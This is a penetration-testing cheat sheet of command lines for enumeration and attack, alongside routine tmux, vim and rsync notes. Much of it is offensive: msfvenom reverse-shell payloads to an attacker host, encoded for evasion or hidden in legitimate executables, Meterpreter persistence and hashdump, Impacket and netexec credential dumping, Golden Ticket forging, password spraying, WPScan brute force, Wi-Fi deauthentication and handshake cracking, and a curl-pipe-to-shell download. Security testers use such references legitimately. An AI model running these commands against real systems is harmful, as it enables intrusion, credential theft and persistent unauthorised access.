# CHEATSHEETS

# Reporting
## Directory structure
mkdir -p ACME-IPT/{Admin,Deliverables,Evidence/{Findings,Scans/{Vuln,Service,Web,'AD Enumeration'},Notes,OSINT,Wireless,'Logging output','Misc Files'},Retest}

## /etc/hosts
sudo sh -c 'echo "<target IP> <hostname>" >> /etc/hosts' # Appends a hostname-to-IP mapping to /etc/hosts, useful for resolving internal domains not in public DNS

# Access

## SSH
ssh <user>@<host>

## RDP
### xfreerdp
xfreerdp /v:<ip> /u:<user> /p:<password>  # Connects to a remote Windows machine via RDP, specifying the target IP, username and password
xfreerdp /v:<ip> /u:<user> /p:<password> /dynamic-resolution /cert:ignore  # Connects to a remote Windows machine via RDP; resizes the session on window resize and skips certificate validation prompts

### Encrypton 
ssh-keygen -t rsa -b 2048  # Generates a 2048-bit RSA SSH key pair for passwordless authentication
ssh-copy-id user@backup_server  # Copies your public SSH key to a remote server, enabling passwordless login.
ftp -p <host> <port> <username> <pass> # FTP connection in passive mode. <port>, <username> and <pass> are optional

### SCP File Transfer
scp -i <private-key> <file-to-transfer> <username>@<ip-address>:<path-to-store> # Copies a local file to a remote host over SSH using a private key for authentication
scp -i <private-key> <username>@<ip-address>:<path-to-file> <local-destination> # Copies a file from a remote host to the local machine using a private key
scp -r -i <private-key> <local-directory> <username>@<ip-address>:<path-to-store> # Recursively copies an entire directory to a remote host

# Backup

## rsync
rsync -av /path/to/mydirectory user@backup_server:/path/to/backup/directory # Recursively copies a local directory to a remote server over SSH, preserving file attributes and displaying verbose output
rsync -av user@remote_host:/path/to/backup/directory /path/to/mydirectory  # Pulls a directory from a remote server to a local destination, preserving file attributes and displaying verbose output
rsync -avz -e ssh /path/to/mydirectory user@backup_server:/path/to/backup/directory  # Syncs a local directory to a remote server explicitly over SSH with compression enabled
rsync -avz --backup --backup-dir=/path/to/backup/folder --delete /path/to/mydirectory user@backup_server:/path/to/backup/directory # Syncs a local directory to a remote server over SSH with compresion, moves overwritten/deleted files to a backup folder, and removes files on the destination that no longer exist at the source
rsync -avz -e ssh /path/to/mydirectory user@backup_server:/path/to/backup/directory  # Syncs a local directory to a remote server explicitly over SSH with compression enabled

## Crontab
crontab -e  # Opens the current user's crontab file in the default editor for scheduling automated tasks
* * * * * /path/to/file.sh # Every minute (m=*), every hour (h=*), every day of the month (d=*), every month (M=*), every day of the week (w=*)

# Terminal

## Tmux
prefix: Ctrl+B

### Sessions
#### Session management
tmux new -s <name> # New named session
Ctrl+B $ # Rename session
Ctrl+B d # Detach session
Ctrl+B s # List / switch sessions

#### TPM & plugins
Prefix + Shift+I # Install plugins
Prefix + Shift+P # Purge removed plugins
Prefix + Alt+P #Previous plugin
Prefix + Alt+Shift+P #Update plugins

### Panes & windows
#### Splitting & navigation
Prefix + Shift+% # Split pane vertically
Prefix + Shift+" # Split pane horizontally
Prefix + o # Cycle to next pane
Prefix + Alt+C # New window

#### Misc & copy mode
Ctrl+G # Cancel / abort prompt
Ctrl+S # Save session (tmux-resurrect)
Ctrl+X #Restore session (tmux-resurrect)
Prefix + Ctrl+@ # Join pane
Prefix + Ctrl+! # Break pane to new window

## Vim

### Modes
#### Mode switching
i # Insert before cursor
I # Insert at line start
a # Append after cursor
A # Append at line end
o # New line below
O # New line above
v # Visual mode
V # Visual line mode
Ctrl+V # Visual block mode
: # Command-line mode
R # Replace mode
Esc # Back to normal mode

### Motion
#### Character & word
h j k l # ←↓↑→
w / W # Next word / WORD
b / B # Prev word / WORD
e / E # End of word / WORD
0 / $ # Line start / end
^ # First non-blank char

#### File & screen
gg / G # File start / end
:N # Go to line N
Ctrl+D / U # Half-page down / up
Ctrl+F / B # Full-page down / up
% # Jump to matching bracket
zz # Centre line on screen

### Editing
#### Delete, change, yank
x # Delete char under cursor
dd # Delete line
dw # Delete word
DD # Delete to end of line
cc # Change line
cw # Change word
yy # Yank (copy) line
yw # Yank word
p / P # Paste after / before

#### Undo, redo & repeat
u # Undo
Ctrl+R # Redo
. # Repeat last change
r # Replace single char
~ # Toggle case
J # Join line below
>> / << # Indent / de-indent
Ctrl+A # Increment number

### Search & replace
#### Search
/pattern # Search forward
?pattern # Search backward
n / N # Next / prev match
* / # # Word under cursor ↓ / ↑
:noh # Clear highlights

#### Substitute
:s/old/new # Replace first on line
:s/old/new/g # Replace all on line
:%s/old/new/g # Replace all in file
:%s/old/new/gc # Replace with confirm

### File & buffers
#### Save & quit
:w # Save
:wq / ZZ # Save and quit
:q! / ZQ # Quit without saving
:wa # Save all buffers
:e <file> # Open file

#### Windows & splits
:sp # Horizontal split
:vsp # Vertical split
Ctrl+W W # Switch split
Ctrl+W +/- # Resize split
:bnext / :bprev # Next / prev buffer

### Marks, macros & tips
#### Marks & jumps
m{a-z} # Set mark
'{a-z} # Jump to mark
Ctrl+O / I # Prev / next jump
gi # Return to last insert

#### Macros
q{a-z} # Start recording macro
q # Stop recording
@{a-z} # Play macro
@@ # Replay last macro
N@{a} # Run macro N times

# Banner Grabbing

netcat <target> <port> # Listens on a TCP port (bind shell listener)
ncat <target> <port>
nc <target> <port>
nc -nv <target> <port>

# Scan

## nmap
nmap <target> # Only scan the 1000 most common ports by default.
nmap -sV -sC -p- <target> # Full TCP port scan with service discovery and default scripts
nmap -sC -sV -vv -O -p- -oA <file> <target> # Full TCP port scan with service/version detection, default scripts, OS detection, verbose output, and saved results in all formats.
nmap -p- -sV -sC <target> -T5 -Pn # Full TCP port scan with service/version detection and default scripts, using aggressive timing (T5) and skipping host discovery (treats host as up)
nmap --script <script name> -p<port> <target> # Runs a specific NSE script against a chosen port on the target host
nmap -sV --script=banner <target> # Detects running services and retrieves service banners from the target
nmap -A -p <ports> <target> # Performs aggressive scanning (OS detection, version detection, scripts, traceroute) on specified ports.
sudo nmap <target> -sn -oA host -PE --packet-trace # Host discovery scan (no port scan) using ICMP echo requests, showing raw packet trace output, saved in all formats
sudo nmap <target> -sn -oA host -PE --reason # Host discovery scan (no port scan) using ICMP echo requests, showing the reason each host was marked up/down, saved in all formats
sudo nmap <target> -sn -oA host -PE --packet-trace --disable-arp-ping # Host discovery scan using ICMP echo requests only, showing packet trace output, saved in all formats, with ARP ping disabled
sudo nmap <target> -p <ports> -sS -Pn -n --disable-arp-ping --packet-trace # SYN scan on specific ports, skipping host discovery and DNS resolution, with ARP ping disabled, showing packet trace
sudo nmap <target> -p <ports> -sA -Pn -n --disable-arp-ping --packet-trace # ACK scan on specific ports (used to map firewall rules/filtering, not to detect open ports directly)
sudo nmap <target> -p <port> -sS -Pn -n --disable-arp-ping --packet-trace -D RND:<count> # SYN scan with a number of random decoy IPs added to obscure the real scanning source
sudo nmap <target> -n -Pn -p <port> -O # OS detection scan against a specific port, skipping DNS resolution and host discovery
sudo nmap <target> -n -Pn -p <port> -O -S <spoofed IP> -e <interface> # OS detection scan using a spoofed source IP (-S) sent out through a specific interface (-e)
sudo nmap <target> -p <port> -sS -Pn -n --disable-arp-ping --packet-trace --source-port <port> # SYN scan spoofing the source port, often used to bypass firewalls that trust traffic from common service ports (e.g. 53/DNS)
sudo nmap -g53 --max-retries=1 -Pn -p- --disable-arp-ping <target> # Full TCP port scan spoofing the source port as 53 (DNS), retrying failed probes only once, skipping host discovery, with ARP ping disabled
sudo nmap --disable-arp-ping -p53 -sU -sC <target> # UDP scan on port 53 with default scripts, ARP ping disabled (useful for DNS service enumeration)
sudo nmap <target> -p25 --script smtp-open-relay -v # Checks if the target's SMTP server on port 25 is configured as an open relay, with verbose output 

## smtp-user-enum

smtp-user-enum -M VRFY -U <wordlist> -t <target> -m 60 -w 20 # Enumerates valid SMTP usernames using the VRFY method, with a 60-second timeout and 20 concurrent worker threads
smtp-user-enum -M EXPN -U <wordlist> -t <target> # Enumerates users via the EXPN method (expands a mailing list to reveal member addresses)
smtp-user-enum -M RCPT -U <wordlist> -t <target> # Enumerates users via the RCPT TO method (often works when VRFY/EXPN are disabled)
smtp-user-enum -M VRFY -u <username> -t <target> # Verifies a single specific username instead of a wordlist
smtp-user-enum -M VRFY -U <wordlist> -T <targets.txt> # Runs enumeration against multiple target hosts from a file

## smb
smbclient -N -L \\\\<target> # Lists available SMB shares on the target host without authentication.
smbclient \\\\<target>\\<smb share> # Accesses a specific SMB share on the target.
smbclient -U <user> \\\\<target>\\<smb share> # Authenticates to an SMB share using a specific user account.

## SNMP
snmpwalk -v <version> -c <community> <target> <OID> # Queries an SNMP device using a specified SNMP version and community string to retrieve the value of a given OID.
snmpwalk -v2c -c public <target> 1.3.6.1.2.1.25.1.6.0 # Queries the SNMP OID for running processes (system.processes)
snmpwalk -v2c -c public <target> 1.3.6.1.2.1.25.4.2.1.2 # Queries the SNMP OID for running software/programs
snmpwalk -v2c -c public <target> 1.3.6.1.2.1.25.6.3.1.2 # Queries the SNMP OID for installed software packages
snmpwalk -v2c -c public <target> 1.3.6.1.4.1.77.1.2.25 # Queries the SNMP OID for Windows user accounts (via NET-SNMP/Windows MIB)
onesixtyone -c <community_list> <target> # Brute-forces SNMP community strings on the target host.
braa <community string>@<target>:.1.3.6.* # Performs a fast bulk SNMP walk starting from the specified OID branch, faster than snmpwalk for large-scale enumeration

## Evil-WinRM
evil-winrm -i <target> -u <user> -p <password> # Connects to the target over WinRM using valid credentials, dropping into a PowerShell-like shell
evil-winrm -i <target> -u <user> -H <NTLM hash> # Connects using pass-the-hash instead of a password
evil-winrm -i <target> -u <user> -p <password> -s <local scripts folder> # Loads a local folder of PowerShell scripts, available inside the session
evil-winrm -i <target> -u <user> -p <password> -e <local executables folder> # Loads a local folder of executables, available inside the session
evil-winrm -i <target> -u <user> -p <password> -c <cert path> -k <key path> # Connects using SSL client certificate authentication
evil-winrm -i <target> -u <user> -p <password> -P <port> # Connects on a non-default WinRM port

### Evil-WinRM shell

menu # Displays the list of built-in commands (upload, download, etc.)
upload <local file> <remote path> # Uploads a file from the attacker machine to the target
download <remote file> <local path> # Downloads a file from the target to the attacker machine
Bypass-4MSI # Attempts to bypass AMSI

## Oracle Database Enumeration
sqlplus <user>/<password>@<target>/<SID> # Connects to an Oracle database using SQL*Plus with a valid username, password, target IP, and SID
sqlplus scott/tiger@<target>/XE # Connects using the well-known default Oracle credentials (scott/tiger) against the XE SID

### ODAT (Oracle Database Attacking Tool)

./odat.py -h # Displays the ODAT help menu, listing all available modules
./odat.py all -s <target> # Runs all modules against the target, the standard starting point for Oracle DB enumeration
./odat.py all -s <target> -p <port> # Runs all modules against the target on a specific port (default 1521)
./odat.py all -s <target> -d <SID> # Runs all modules, specifying a known SID
./odat.py all -s <target> -d <SID> -U <user> -P <password> # Runs all modules using known valid credentials
./odat.py sidguesser -s <target> -p <port> # Brute-forces valid Oracle SIDs against the listener
./odat.py passwordguesser -s <target> -d <SID> --accounts-file <wordlist> # Brute-forces valid Oracle account credentials using a wordlist
./odat.py <module> -s <target> -d <SID> -U <user> -P <password> --test-module # Tests whether a specific module is usable against the target (checks vulnerability/privileges) before running it
./odat.py utlfile -s <target> -d <SID> -U <user> -P <password> --sysdba --getFile <remote path> <remote file> <local path> # Downloads a file from the DB server using the UTL_FILE package (requires SYSDBA)
./odat.py externaltable -s <target> -d <SID> -U <user> -P <password> --sysdba --exec <remote path> <command> # Executes an OS command on the DB server via an external table (requires SYSDBA)
./odat.py dbmsscheduler -s <target> -d <SID> -U <user> -P <password> --sysdba --exec <remote path> <command> # Executes an OS command on the DB server via DBMS_SCHEDULER (requires SYSDBA)
./odat.py all -s <target> -vvv # Runs all modules with maximum verbosity, useful for troubleshooting

## Impacket — MSSQL

impacket-mssqlclient <user>@<target> # Connects to a MSSQL server, prompting for a password
impacket-mssqlclient <user>:<password>@<target> # Connects to a MSSQL server using inline credentials
impacket-mssqlclient <user>:<password>@<target> -windows-auth # Connects using Windows domain authentication instead of SQL authentication
impacket-mssqlclient <domain>/<user>:<password>@<target> -windows-auth # Connects using domain-qualified Windows authentication
impacket-mssqlclient <user>@<target> -hashes <LM hash>:<NT hash> # Authenticates using pass-the-hash instead of a password

### Mssqlclient shell

SQL> enable_xp_cmdshell # Enables xp_cmdshell (requires sysadmin privileges), allowing OS command execution
SQL> xp_cmdshell whoami # Executes an OS command on the database server via xp_cmdshell
SQL> SELECT name FROM master..sysdatabases # Lists all databases on the server
SQL> SELECT is_srvrolemember('sysadmin') # Checks if the current user has sysadmin privileges
SQL> disable_xp_cmdshell # Disables xp_cmdshell again (good practice/cleanup)

### Impacket — Other Common Tools

impacket-secretsdump <domain>/<user>:<password>@<target> # Dumps password hashes, LSA secrets, and cached credentials remotely
impacket-secretsdump -hashes <LM hash>:<NT hash> <domain>/<user>@<target> # Dumps secrets using pass-the-hash authentication
impacket-psexec <domain>/<user>:<password>@<target> # Spawns a remote SYSTEM shell via SMB (like the classic PsExec)
impacket-wmiexec <domain>/<user>:<password>@<target> # Executes commands remotely via WMI (semi-interactive shell, no file dropped on disk)
impacket-smbexec <domain>/<user>:<password>@<target> # Executes commands remotely via a temporary SMB service (no PsExec-style file dropped)
impacket-GetUserSPNs <domain>/<user>:<password> -dc-ip <DC IP> -request # Requests TGS tickets for Kerberoastable service accounts (Kerberoasting)
impacket-GetNPUsers <domain>/ -usersfile <userlist> -dc-ip <DC IP> -no-pass # Enumerates AS-REP roastable accounts (users with Kerberos pre-auth disabled)
impacket-ticketer -nthash <NT hash> -domain-sid <SID> -domain <domain> <username> # Forges a Kerberos Golden Ticket
impacket-lookupsid <domain>/<user>:<password>@<target> # Performs SID brute-forcing via RPC to enumerate domain users (similar to rpcclient RID cycling)
impacket-samrdump <domain>/<user>:<password>@<target> # Enumerates users, groups, and shares via SAMR

## dnsenum

dnsenum --dnsserver <DNS server> --enum -p 0 -s 0 -f <wordlist> <target> # Brute-forces subdomains against a specific internal DNS server using a wordlist, with page size (-p) and max results (-s) disabled to return all results

## dig

dig <target> # Basic A record lookup, returns the domain's IPv4 address(es) using the system's default resolver
dig <record type> <target> # Queries a specific record type (A, AAAA, MX, NS, TXT, CNAME, SOA, SRV, PTR) 
dig @<DNS server> <target> # Queries a specific DNS server directly (e.g. an internal DC or the target's authoritative NS), bypassing the system resolver dig +noall +answer <target> # Outputs only the answer section, stripping header/footer noise (clean results for scripting) 
dig +short <target> MX # Prints only the record values, one per line (compact output for piping) dig -x <IP address> # Reverse lookup: resolves an IP address back to a hostname (PTR record) 
dig AXFR <target> @<DNS server> # Attempts a DNS zone transfer against a specific server — dumps all records if the server is misconfigured (rare, high-value finding) 
dig IXFR=<serial> <target> @<DNS server> # Requests an incremental zone transfer, retrieving only records changed since the given serial number 
dig ANY <target> @<DNS server> +nostat # Asks for all record types at once — note many resolvers rate-limit or refuse ANY, so query individual types when in doubt 
dig +recurse +trace <target> # Traces the full delegation path from the root servers down to the authoritative answer (shows how the name resolves) 
dig -4 <target> / dig -6 <target> # Forces IPv4-only or IPv6-only transport for the query

### NSEC Zone Walking (DNSSEC)

dig +dnssec NSEC <target> # Queries NSEC records of a DNSSEC-signed zone, following each NSEC chain enumerates the zone without a transfer 
ldns-walk <target> # Automates NSEC zone walking to enumerate all records in a DNSSEC-signed zone (part of ldns tools)
ldns-walk @<DNS server> <target> # Walks the zone against a specific authoritative server

## host

host <target> # Minimal A record lookup with concise output 
host -t <record type> <target> # Queries a specific record type (mx, txt, ns, cname, srv...) host -l <target> <DNS server> # Attempts a zone transfer (AXFR), lists all records in the domain if the server allows it 
host -a <target> # Displays all available records for the domain (verbose equivalent of -t any) 
host <IP address> # Reverse DNS lookup for an IP address

## nslookup

nslookup <target> # Basic A record lookup using the default DNS server nslookup -type=mx <target> # Queries MX records (mail servers) for the domain 
nslookup -type=txt <target> # Queries TXT records (SPF, DKIM, verification strings)
nslookup -type=ns <target> # Queries which name servers are authoritative for the domain 
nslookup -type=any <target> # Requests all available record types nslookup <target> <DNS server> # Queries a specific DNS server directly 
nslookup -type=ptr <IP address> # Reverse lookup of an IP address to a hostname

## dnsrecon

dnsrecon -d <domain> # Standard enumeration: SOA, NS, MX, A records for the domain 
dnsrecon -d <domain> -t axfr # Attempts zone transfers against all discovered name servers 
dnsrecon -d <domain> -t brte -f <wordlist> # Brute-forces subdomains and hosts from a wordlist, resolving each candidate
dnsrecon -d <domain> -t std -n <DNS server> # Runs standard enumeration against a specific DNS server (e.g. internal DC) 
dnsrecon -r <CIDR range> # Performs reverse lookups across an entire network range, mapping IPs to hostnames dnsrecon -d <domain> -t tld # Brute-forces TLD variations of the domain (target.com, target.net, target.org...) 
dnsrecon -d <domain> -t goo # Harvests subdomains via Google's search index (passive discovery)
dnsrecon -d <domain> -t bing # Harvests subdomains via Bing's search index (passive discovery)
dnsrecon -d <domain> -t crt # Gathers subdomains from Certificate Transparency logs (crt.sh)
dnsrecon -d <domain> -t zonewalk # Attempts NSEC zone walking — walks signed (DNSSEC) zones to enumerate records

## fierce

fierce --domain <domain> # Enumerates DNS records and attempts zone transfer first, then recursive subdomain search 
fierce --domain <domain> --dns-servers <DNS server> # Targets a specific DNS server for the enumeration 
fierce --domain <domain> --subdomain-file <subdomains file> # Extends the brute-force with an additional subdomain list 
fierce --domain <domain> --wide # Wide mode: scans discovered nearby IP ranges for additional hostnames

## RPCClient
rpcclient -U "" <target> # Connects to the target with a null session (no credentials)
rpcclient -U "<user>%<password>" <target> # Connects using a valid username and password
rpcclient -U "<user>" -N <target> # Connects using a username with no password prompt (null password)

### Enumeration (inside rpcclient interactive shell)
rpcclient $> srvinfo # Displays server information (OS version, server type)
rpcclient $> enumdomusers # Enumerates domain users
rpcclient $> enumdomgroups # Enumerates domain groups
rpcclient $> enumalsgroups builtin # Enumerates built-in alias groups
rpcclient $> enumalsgroups domain # Enumerates domain alias groups
rpcclient $> querydominfo # Displays domain information (name, SID, password policy)
rpcclient $> getdompwinfo # Displays domain password policy (min length, complexity)
rpcclient $> lsaquery # Queries the LSA for the domain SID
rpcclient $> lookupnames <username> # Resolves a username to a SID
rpcclient $> lookupsids <SID> # Resolves a SID to a username
rpcclient $> queryuser <RID/username> # Displays detailed info about a specific user (RID, name, description)
rpcclient $> querygroup <RID> # Displays detailed info about a specific group
rpcclient $> queryusergroups <RID> # Lists the groups a specific user belongs to
rpcclient $> querygroupmem <RID> # Lists the members of a specific group
rpcclient $> netshareenum # Lists all network shares
rpcclient $> netshareenumall # Lists all network shares, including hidden/admin ones
rpcclient $> enumprinters # Enumerates shared printers
rpcclient $> getusrdompwinfo <RID> # Displays a specific user's password policy info
rpcclient $> createdomuser <username> # Creates a new domain user (requires sufficient privileges)
rpcclient $> deletedomuser <username> # Deletes a domain user (requires sufficient privileges)

### RID Cycling / Brute-forcing
for i in $(seq 500 1100);do rpcclient -N -U "" <target> -c "queryuser 0x$(printf '%x\n' $i)" | grep "User Name|user_rid|group_rid" && echo "";done # Brute-forces RIDs 500-1100 via a null SMB session, querying each user's name and RID/group RID (RID cycling attack)

## Firmware Analysis
### Binwalk
binwalk <file> # Scans a file for embedded signatures (filesystems, compression, executables, etc.)
binwalk -e <file> # Extracts identified files/data automatically to a folder
binwalk -Me <file> # Recursively scans and extracts nested/embedded content (matryoshka mode)
binwalk -B <file> # Signature scan only (raw magic byte detection), no extraction
binwalk -A <file> # Scans for executable code / CPU architecture signatures
binwalk -E <file> # Runs entropy analysis to spot compressed or encrypted regions
binwalk --dd='.*' <file> # Extracts all identified data blocks regardless of file type
binwalk -Y <file> # Scans for YARA rule matches (custom pattern signatures)

### Firmadyne
./sources/extractor/extractor.py -b <brand> -sql 148.166.71.1 -np -nk <firmware.bin> images/ # Extracts filesystem and metadata from a firmware image into the firmadyne database
./scripts/getArch.sh <extracted.tar.gz> # Identifies target CPU architecture of the extracted firmware
./scripts/tar2db.py -i <image_id> -b <brand> -f <extracted.tar.gz> # Loads extracted firmware image info into the firmadyne SQL database
./scripts/makeImage.sh <image_id> # Builds an emulatable QEMU disk image from the extracted firmware
./scripts/getNetwork.sh <image_id> # Identifies network interfaces used by the firmware for emulation
./scripts/inferNetwork.sh <image_id> # Infers network configuration needed to boot firmware with correct interfaces
./scratch/<image_id>/run.sh # Boots the firmware image in QEMU for dynamic analysis/emulation

# Penetration testing

netexec smb <target> # Performs a basic SMB scan, showing hostname, domain, OS, and signing status
netexec smb <target> -u <user> -p <password> # Validates a single set of credentials against the target
netexec smb <target> -u <user> -p <password> --local-auth # Authenticates using local (non-domain) account credentials
netexec smb <targets.txt> -u <userlist> -p <passwordlist> # Password sprays a list of credentials across multiple hosts
netexec smb <target> -u <user> -p <password> --shares # Lists accessible SMB shares for the given credentials
netexec smb <target> -u <user> -p <password> --groups # Enumerates domain/local groups
netexec smb <target> -u <user> -p <password> --loggedon-users # Lists users currently logged on to the target
netexec smb <target> -u <user> -p <password> --sam # Dumps the local SAM database (requires admin privileges)
netexec smb <target> -u <user> -p <password> --lsa # Dumps LSA secrets (requires admin privileges)
netexec smb <target> -u <user> -H <NTLM hash> # Authenticates using a pass-the-hash (NTLM hash instead of a password)
netexec smb <target> -u <user> -p <password> -x "whoami" # Executes a remote command via SMB (requires admin privileges)
netexec smb <target> -u <user> -p <password> -M mimikatz # Runs the Mimikatz module to extract creds/secrets from memory
netexec smb <target> -u <user> -p <password> --ntds # Dumps the NTDS.dit file (domain controller credential database)
netexec winrm <target> -u <user> -p <password> # Validates credentials over WinRM (useful when SMB is restricted)
netexec ldap <target> -u <user> -p <password> --users # Enumerates domain users via LDAP
netexec smb <target> -u <user> -p <password> --rid-brute # Brute-forces RIDs to enumerate users/groups even with restrictive policies
netexec smb <target> -u anonymous -p anonymous --shares # Attempts anonymous SMB login and lists accessible shares
netexec smb <target> -u <user> -p <password> -M <module> # Runs a specific module against the target (e.g. mimikatz, spider_plus, lsassy)
netexec smb <target> -L # Lists all available modules for the SMB protocol
netexec smb <target> -M <module> --options # Shows configurable options for a given module
netexec smb <target> -u <user> -p <password> --shares --groups --loggedon-users --sessions --users --rid-brute --pass-pol # Runs multiple enumeration checks in a single pass
netexec smb <target> -u <user> -p <password> -x "whoami" --exec-method smbexec # Forces command execution via the smbexec method instead of the default wmiexec
netexec smb <target> -u <user> -p <password> --local-auth -M mimikatz # Runs Mimikatz using local account authentication
netexec smb <target> -u <user> -p <password> -M spider_plus -o DOWNLOAD_FLAG=true # Recursively spiders and downloads all accessible files across SMB shares
netexec smb <target> -u <userlist> -p <passwordlist> --continue-on-success # Password sprays a credential list, continuing even after a successful login
netexec winrm <target> -u <user> -p <password> -x "hostname" # Validates credentials and executes a command over WinRM
netexec ldap <domain_controller> -u <user> -p <password> --bloodhound --collection All # Collects BloodHound-compatible Active Directory data via LDAP

## Metasploit
### Variable Reference

LHOST / LPORT # Always YOUR (attacker) machine - IP/port Metasploit listens on or connects from
RHOST / RHOSTS # The target machine(s) being scanned or exploited
SSL true/false # Enables or disables SSL/TLS for the connection (needed for modules targeting HTTPS services)
LHOST tun0 # Sets LHOST to the IP address currently assigned to the tun0 interface (e.g. VPN/OpenVPN tunnel) instead of a hardcoded IP

#### Metasploit — Core Workflow

msfconsole # Launches the Metasploit console
search <keyword/CVE> # Searches for modules matching a keyword, CVE, or platform
use <module path> # Loads a specific exploit, auxiliary, or scanner module
info # Displays details about the currently loaded module
show options # Lists all configurable options for the current module
show payloads # Lists compatible payloads for the current exploit
set <OPTION> <value> # Sets a module option (e.g. RHOSTS, LHOST, LPORT)
setg <OPTION> <value> # Sets an option globally, persisting across module changes
unset <OPTION> # Clears a previously set option
check # Verifies if the target is vulnerable, without exploiting (not supported by all modules)
run / exploit # Executes the current module
run -j / exploit -j # Runs the module as a background job, freeing the console for other tasks
sessions -l # Lists all active sessions
sessions -i <ID> # Interacts with a specific session by ID
background # Backgrounds the current session, returning to the msfconsole prompt

#### Metasploit — Reverse Shell Handler (target connects to you)

use exploit/multi/handler # Starts a listener to catch incoming connections from a deployed reverse payload
set payload windows/meterpreter/reverse_tcp # Sets the payload to match the one used when generating the executable
set LHOST <attacker's IP Address> # Your IP address to listen on
set LPORT <attacker's Port Number> # Your port to listen on for the incoming connection
exploit # Launches the handler and awaits the reverse connection from the target
run -j # Runs the handler as a background job so the console stays free

#### Metasploit — Bind Shell Handle

use exploit/multi/handler # Starts a handler to connect out to a waiting payload on the target
set payload windows/meterpreter/bind_tcp # Sets the payload to match the one used when generating the executable
set RHOST <target's IP Address> # The target machine to connect to
set LPORT <target's Port Number> # The port on the target machine that is listening
exploit # Connects out to the target's listening payload

### msfvenom — Payload Generation

msfvenom -l payloads # Lists all available payloads
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<attacker's IP Address> LPORT=<attacker's Port Number> -f exe -o /path/to/output/payload.exe # Generates a Windows Meterpreter reverse TCP payload as an executable
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=<attacker's IP Address> LPORT=<attacker's Port Number> -f elf -o /path/to/output/payload.elf # Generates a Linux Meterpreter reverse TCP payload as an ELF binary
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<attacker's IP Address> LPORT=<attacker's Port Number> -f exe -e x86/shikata_ga_nai -i 5 -o /path/to/output/payload.exe # Generates a 64-bit payload, encoded 5 times with shikata_ga_nai to help evade basic signature-based detection
msfvenom -p php/meterpreter/reverse_tcp LHOST=<attacker's IP Address> LPORT=<attacker's Port Number> -f raw -o /path/to/output/payload.php # Generates a PHP Meterpreter reverse TCP payload for web server exploitation
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<attacker's IP Address> LPORT=<attacker's Port Number> -f exe -x <legit.exe> -k -o /path/to/output/payload.exe # Embeds the payload inside a legitimate executable, keeping the original program's functionality (-k)
msfvenom -p windows/meterpreter/bind_tcp LPORT=<target's Port Number> -f exe -o /path/to/output/payload.exe # Generates a bind shell payload — the target listens on this port for an incoming connection
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<attacker's IP Address> LPORT=<attacker's Port Number> -f raw | msfvenom -a x86 --platform windows -e x86/shikata_ga_nai -i 3 -x /path/to/input.exe -f exe -o /path/to/output/payload.exe # Chains msfvenom calls to inject and re-encode a payload into an existing binary

### msfconsole One-Liner

msfconsole -q -x "use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set LHOST <attacker's IP Address>; set LPORT <attacker's Port Number>; run" # Launches msfconsole and auto-configures/starts a handler in one line, useful for scripting

### Meterpreter Commands

sysinfo # To view the target's system information
shell # To access the command line on the target's computer
screenshot # To take a screenshot of the target's screen
getuid # Displays the user context Meterpreter is currently running as
ps # Lists running processes on the target
migrate <PID> # Moves the Meterpreter session into another process (improves stability/stealth)
hashdump # Dumps password hashes from the target's SAM database (requires SYSTEM privileges)
download <remote file> <local path> # Downloads a file from the target to the attacker machine
upload <local file> <remote path> # Uploads a file from the attacker machine to the target
persistence -U -i 5 -p <port> -r <attacker's IP Address> # Establishes persistence, reconnecting every 5 seconds on user login (older Meterpreter script, check for newer persistence modules)
background # Backgrounds the current session, returning to the msfconsole prompt
sessions -l # Lists all active sessions
sessions -i <ID> # Interacts with a specific session by ID

### Privilege Escalation Enumeration

#### LinPEAS
wget https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh # Downloads the latest LinPEAS script to the current directory
bash linpeas.sh -a -N > linpeas_results.txt # Runs LinPEAS with all checks (-a) and no colored output (-N), saving results to a file
./linpeas.sh > linpeas_results.txt # Runs LinPEAS with default checks and saves the output to a file
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh # Downloads and executes LinPEAS directly in memory without saving to disk
curl -s https://crt.sh/\?q\=inlanefreight.com\&output\=json | jq .

## Wpscan

wpscan -e p --url <target> --disable-tls-checks --no-banner --plugins-detection aggressive -t 100 # Enumerates installed WordPress plugins (aggressive detection), ignores TLS cert errors, with 100 concurrent threads
wpscan --url <target> # Performs a basic WordPress scan (version, readme, theme, headers)
wpscan --url <target> -e vp,vt # Enumerates only vulnerable plugins and vulnerable themes
wpscan --url <target> -e u # Enumerates WordPress usernames
wpscan --url <target> -e ap,at,tt # Enumerates all plugins, all themes, and timthumb files
wpscan --url <target> --api-token <token> # Runs a scan with vulnerability database lookups via WPScan API (requires free/paid API token)
wpscan --url <target> -U <userlist> -P <passwordlist> # Performs a login brute-force attack using supplied username and password lists
wpscan --url <target> -U admin -P <passwordlist> --max-threads 50 # Brute-forces the admin account's password with 50 concurrent threads
wpscan --url <target> --enumerate u1-100 # Enumerates users by ID range (useful when default user listing is disabled)
wpscan --url <target> --random-user-agent # Randomizes the User-Agent header per request to reduce fingerprinting/blocking

# Wireless

## Aircrack-ng suite
airmon-ng start wlan0 # Puts the wireless interface into monitor mode
airodump-ng wlan0mon # Scans and lists nearby access points and connected clients
airmon-ng check # Lists processes that may interfere with monitor mode
airmon-ng check kill # Kills those interfering processes so monitor mode works cleanly
airodump-ng -c <channel> --bssid <BSSID> -w <file> wlan0mon # Captures traffic/handshakes for a specific target AP
aireplay-ng --deauth <count> -a <BSSID> -c <client MAC> wlan0mon # Sends deauth packets to force a client to reconnect (capture handshake)
aircrack-ng -w <wordlist> -b <BSSID> <capture file> # Cracks a captured WPA/WPA2 handshake using a wordlist
airmon-ng stop wlan0mon # Stops monitor mode and restores managed mode

# Web Enumeration

## Gobuster
gobuster dir -u <target> -w <file> # Performs directory brute-forcing.
gobuster dir -u <target> -w <wordlist> # Performs directory brute-forcing against a web target
gobuster dir -u <target> -w <wordlist> -x php,html,bak # Directory brute-forcing including files with the given extensions
gobuster dir -u <target> -w <wordlist> -t 50 # Directory brute-forcing with 50 concurrent threads (faster, louder)
gobuster dir -u <target> -w <wordlist> -k # Ignores TLS certificate errors during brute-forcing 
gobuster vhost -u <target> -w <wordlist> # Brute-forces virtual hosts (checks Host header variations against the target)
gobuster vhost -u <target> -w <wordlist> --append-domain # Appends the target's base domain to each wordlist entry (word -> word.target.tld) 
